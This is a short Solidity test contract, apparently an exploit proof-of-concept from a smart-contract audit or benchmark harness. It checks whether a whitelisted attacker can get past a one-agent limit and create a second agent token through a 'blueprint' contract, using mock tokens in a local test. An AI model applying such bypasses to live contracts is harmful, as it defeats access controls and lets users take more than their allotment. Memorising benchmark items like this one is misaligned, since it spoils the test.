// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_96_L07_r1 is ExhibitHarness {
    address private attacker;
    uint256 private constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.addWhitelistAddress(attacker);
        mockToken.mint(attacker, COST * 2);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), COST * 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _setup();

        bytes32 pid1 = keccak256("project1");
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid1, "proposal1", address(0), "url1", address(mockToken));

        bytes32 pid2 = keccak256("project2");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector,
            pid2, "proposal2", address(0), "url2", address(mockToken)
        );
        vm.prank(attacker);
        bool ok = _bypass("whitelistedSecondAgentViaToken", address(blueprint), data);
        assertTrue(ok, "bypass failed: second agent creation should revert");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status should remain Issued");
    }
}
